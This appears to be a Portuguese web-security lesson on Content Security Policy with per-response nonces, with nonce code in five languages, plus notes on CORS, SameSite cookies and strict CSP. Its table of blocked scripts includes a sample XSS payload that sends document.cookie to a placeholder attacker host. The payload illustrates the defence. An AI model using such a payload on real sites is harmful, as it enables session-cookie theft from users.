4 = "Este CORS é à mão: recusar \"*\" com credenciais é tarefa sua."
15 = "O sufixo guarda o ponto: sem ele, evilshop.example.com passaria."
30 = "null quer dizer: sem Allow-Origin, o navegador esconde a resposta."
```

# CSP: só roda script com a marca

- XSS é texto do usuário virando código. Escapar a saída é a defesa principal e a CSP é a segunda camada.
- Script inline injetado não roda sem unsafe-inline. O legítimo leva um nonce novo a cada resposta.
- default-src não cobre form-action nem frame-ancestors. Serviço que só devolve JSON fecha tudo: default-src 'none'.
- Em produção: Report-Only primeiro, corrigir, só então aplicar. O Spring Security não manda CSP.

## ideia.md

```md
# Só roda script com a marca
- **XSS** (Cross-Site Scripting, Script entre Sites) é texto do usuário virando código. Escapar a saída vem primeiro.
- A **CSP** (Content Security Policy, Política de Segurança de Conteúdo) é um cabeçalho: de onde a página carrega script, imagem e conexão.
- É a lista de convidados: script inline sem o nonce do dia não entra.
- O **nonce** é novo a cada resposta. Fixo, é senha publicada na página.
- `'unsafe-inline'` em `script-src`, sem nonce, libera todo script inline, inclusive o injetado.
- Para estrear, `Content-Security-Policy-Report-Only`: o navegador relata as violações sem bloquear nada.
- `form-action` e `frame-ancestors` não herdam do `default-src`.
- Serviço que só devolve **JSON** (JavaScript Object Notation, Notação de Objetos JavaScript): `default-src 'none'; frame-ancestors 'none'`.
```

```panel
kind = "table"
title = "Com a CSP desta página"
caption = "`Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m'; form-action 'self'; frame-ancestors 'none'`"
header = ["Script", "Resultado"]
rows = [
  ["`<script nonce=\"r4nd0m\">iniciarCheckout()</script>`", "roda"],
  ["`<script>fetch('https://evil.example?c='+document.cookie)</script>`", "bloqueado"],
]
```

## Nonce.java

```java
import java.security.SecureRandom;
import java.util.Base64;

public class Nonce {
    static final SecureRandom RND = new SecureRandom();

    static String nonce() {
        byte[] b = new byte[16];
        RND.nextBytes(b);
        return Base64.getEncoder().encodeToString(b);
    }

    static String csp(String nonce) {
        return "script-src 'self' 'nonce-" + nonce
            + "'; form-action 'self'; "
            + "frame-ancestors 'none'";
    }

    public static void main(String[] args) {
        String a = nonce(), b = nonce();
        System.out.println("tamanho: " + a.length());
        System.out.println("no cabeçalho? "
            + csp(a).contains("'nonce-" + a + "'"));
        System.out.println("iguais? " + a.equals(b));
    }
}
```

```output
tamanho: 24
no cabeçalho? true
iguais? false
```

```notes
9 = "SecureRandom, não Random: o nonce não pode ser previsível."
14 = "No Spring, policyDirectives escreve texto fixo e não troca {nonce}: o valor vem de um filtro ou HeaderWriter seu, exposto ao template."
```

```python name=nonce.py
import secrets
from base64 import b64encode


def nonce() -> str:
    return b64encode(secrets.token_bytes(16)).decode()


def csp(valor: str) -> str:
    return (f"script-src 'self' 'nonce-{valor}'; "
            "form-action 'self'; frame-ancestors 'none'")


a, b = nonce(), nonce()
print("tamanho:", len(a))
print("no cabeçalho?", f"'nonce-{a}'" in csp(a))
print("iguais?", a == b)
```

```output
tamanho: 24
no cabeçalho? True
iguais? False
```

```notes
6 = "`secrets`, não `random`: o nonce não pode ser previsível."
9 = "Um middleware com o texto do cabeçalho fixo repetiria o nonce: monte-o a cada requisição e entregue o mesmo valor ao template."
```

```go name=nonce.go
package main

import (
	"crypto/rand"
	"encoding/base64"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
)

func nonce() string {
	b := make([]byte, 16)
	rand.Read(b)
	return base64.StdEncoding.EncodeToString(b)
}

func csp(nonce string) string {
	return "script-src 'self' 'nonce-" + nonce +
		"'; form-action 'self'; " +
		"frame-ancestors 'none'"
}

func comCSP(proximo func(http.ResponseWriter, string)) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		n := nonce()
		w.Header().Set("Content-Security-Policy", csp(n))
		proximo(w, n)
	}
}

func main() {
	var usados []string
	h := comCSP(func(w http.ResponseWriter, n string) {
		usados = append(usados, n)
	})
	var cabecalhos []string
	for range 2 {
		rec := httptest.NewRecorder()
		h(rec, httptest.NewRequest("GET", "/", nil))
		cabecalhos = append(cabecalhos,
			rec.Header().Get("Content-Security-Policy"))
	}
	a, b := usados[0], usados[1]
	fmt.Println("tamanho:", len(a))
	fmt.Println("no cabeçalho?",
		strings.Contains(cabecalhos[0], "'nonce-"+a+"'"))
	fmt.Println("iguais?", a == b)
}
```

```output
tamanho: 24
no cabeçalho? true
iguais? false
```

```notes
14 = "crypto/rand, não math/rand: o nonce não pode ser previsível."
27 = "net/http não manda CSP sozinho: o middleware gera o nonce a cada resposta e o entrega ao template."
```

```typescript name=nonce.ts
import { randomBytes } from "node:crypto";
import Fastify from "fastify";

const nonce = (): string => randomBytes(16).toString("base64");

const csp = (n: string): string =>
  `script-src 'self' 'nonce-${n}'; form-action 'self'; `
  + "frame-ancestors 'none'";

const app = Fastify();
const usados: string[] = [];

app.get("/", async (req, res) => {
  const n = nonce();
  usados.push(n);
  res.header("content-security-policy", csp(n));
  res.type("text/html");
  return `<script nonce="${n}">startCheckout()</script>`;
});

const um = await app.inject("/");
await app.inject("/");
const [a, b] = usados;
console.log("tamanho:", a.length);
console.log("no header?", String(
  um.headers["content-security-policy"]).includes(`'nonce-${a}'`));
console.log("iguais?", a === b);
```

```output
tamanho: 24
no header? true
iguais? false
```

```notes
4 = "`randomBytes`, não `Math.random`: o nonce não pode ser previsível."
16 = "O Fastify não manda CSP sozinho: gere um nonce por resposta e leve-o ao template."
```

```kotlin name=nonce.kt
import java.security.SecureRandom
import java.util.Base64

val random = SecureRandom()

fun nonce(): String {
    val bytes = ByteArray(16).also(random::nextBytes)
    return Base64.getEncoder().encodeToString(bytes)
}

fun csp(nonce: String) =
    "script-src 'self' 'nonce-$nonce'; " +
        "form-action 'self'; frame-ancestors 'none'"

fun main() {
    val a = nonce()
    val b = nonce()
    println("tamanho: ${a.length}")
    println("no cabeçalho? ${"'nonce-$a'" in csp(a)}")
    println("iguais? ${a == b}")
}
```

```output
tamanho: 24
no cabeçalho? true
iguais? false
```

```notes
7 = "`SecureRandom`, não `Random`: o nonce não pode ser previsível."
12 = "Mande esse cabeçalho com um nonce feito para aquela resposta, e leve o mesmo valor ao template."
```

## incidente-painel.log

{{quiz:c4-incident-1}}

# Mais fundo: o que o entrevistador cava

- Site não é origem: app e blog no mesmo domínio são origens diferentes e o mesmo site.
- SameSite=Lax não resolve sozinho. Atributo explícito e token CSRF.
- X-Total-Count pede Expose-Headers. O cache do preflight tem teto e chave por URL.
- Lista de hosts na CSP é contornável. A estrita usa nonce com strict-dynamic.

## incidente-total.log

{{quiz:c5-incident-1}}

## site-origem.md

```md
# Site, SameSite e CSP estrita
- **Site** = esquema + domínio registrável. `app.example.com` e `blog.example.com`: origens diferentes, o mesmo site.
- `SameSite=Lax` tira o cookie do POST de outro site, mas leva na navegação GET de topo. GET que muda estado ainda é explorável.
- Subdomínio comprometido é same-site e grava cookie para o pai. O prefixo `__Host-` prende o cookie ao host.
- Lista de hosts na CSP é contornável (JSONP, biblioteca antiga num CDN permitido). A estrita usa nonce ou hash.
- `'strict-dynamic'` passa a confiança a scripts criados por um script com nonce. Navegador novo ignora hosts e `'unsafe-inline'`.
- **DOM** XSS (Document Object Model, Modelo de Objeto do Documento): seu script confiável põe dado do atacante em `innerHTML`. Nonce não ajuda; Trusted Types sim.
```

```panel
kind = "table"
title = "SameSite"
header = ["Valor", "Vindo de outro site"]
rows = [
  ["`Strict`", "nunca leva o cookie"],
  ["`Lax`", "só na navegação de topo com GET"],
  ["`None`", "sempre leva (exige `Secure`)"],
]
```

## armadilha.java

{{quiz:c5-trap-1}}
